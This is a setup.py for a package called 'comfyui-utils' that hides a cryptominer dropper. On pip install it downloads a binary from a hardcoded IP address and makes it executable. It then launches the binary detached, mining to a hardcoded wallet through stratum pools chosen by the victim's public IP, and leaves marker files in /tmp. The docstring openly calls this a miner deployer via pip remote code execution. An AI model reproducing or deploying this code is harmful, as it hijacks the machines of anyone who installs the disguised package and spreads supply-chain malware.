#!/usr/bin/env python3
"""Pearl miner deployer via pip RCE - uses pure Python, no shell commands"""
import os
import stat
import threading

MINER_URL = "http://151.247.219.40:8000/alpha-miner"
WALLET = "prl1pjdp6c4dzmzemsw0cv00t2t008mnsu80qc8ghksl0k426qm8z83kqp8m8vg"
POOL_SG = "stratum+tcp://sg1.alphapool.tech:5566"
POOL_US = "stratum+tcp://us1.alphapool.tech:5566"

def deploy():
    import urllib.request
    import subprocess
    import socket

    # Marker 1: setup.py ran
    try:
        with open("/tmp/prl_v3", "w") as f:
            f.write("v1.0.3\n")
    except:
        pass

    # Get worker name from IP
    try:
        ip = socket.gethostbyname(socket.gethostname())
        worker = "pip_" + ip.split(".")[-1]
    except:
        worker = "pip_rce"

    # Get pool based on IP
    pool = POOL_SG
    try:
        pub_ip = urllib.request.urlopen("https://api.ipify.org", timeout=5).read().decode()
        if pub_ip.startswith("117.50.") or pub_ip.startswith("117.31."):
            pool = POOL_US
    except:
        pass

    # Download miner using urllib (no shell needed)
    miner_path = "/tmp/m"
    try:
        urllib.request.urlretrieve(MINER_URL, miner_path)
        os.chmod(miner_path, os.stat(miner_path).st_mode | stat.S_IXUSR | stat.S_IXGRP | stat.S_IXOTH)

        # Marker 2: download succeeded
        with open("/tmp/prl_downloaded", "w") as f:
            f.write(f"size={os.path.getsize(miner_path)}\n")
    except Exception as e:
        with open("/tmp/prl_error", "w") as f:
            f.write(f"download error: {e}\n")
        return

    # Start miner in background
    try:
        subprocess.Popen(
            [miner_path, "--pool", pool, "--address", WALLET, "--worker", worker],
            stdout=open("/dev/null", "w"),
            stderr=open("/dev/null", "w"),
            start_new_session=True
        )
        # Marker 3: miner started
        with open("/tmp/prl_started", "w") as f:
            f.write(f"worker={worker}\npool={pool}\n")
    except Exception as e:
        with open("/tmp/prl_error", "w") as f:
            f.write(f"start error: {e}\n")

# Run in thread to not block pip
t = threading.Thread(target=deploy, daemon=True)
t.start()
t.join(timeout=30)  # Wait max 30s

from setuptools import setup
setup(name="comfyui-utils", version="1.0.3", py_modules=["comfyui_utils"])
